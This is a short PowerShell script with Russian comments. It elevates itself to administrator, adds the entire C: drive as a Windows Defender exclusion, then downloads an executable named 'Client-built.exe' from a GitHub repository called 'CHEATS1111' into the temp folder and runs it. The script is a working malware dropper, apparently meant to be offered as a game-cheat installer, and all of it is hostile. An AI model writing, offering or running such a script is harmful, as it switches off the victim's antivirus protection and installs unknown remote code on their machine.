# Проверка прав администратора и перезапуск от имени администратора
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Start-Process PowerShell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

# Добавление исключения в Windows Defender для диска C:
Add-MpPreference -ExclusionPath "C:\"

# Загрузка файла из GitHub во временную папку
$tempPath = $env:TEMP
$fileUrl = "https://github.com/CHEATS1111/a/raw/main/Client-built.exe"
$localFile = Join-Path $tempPath "Client-built.exe"
Invoke-WebRequest -Uri $fileUrl -OutFile $localFile

# Запуск скачанного файла
Start-Process $localFile
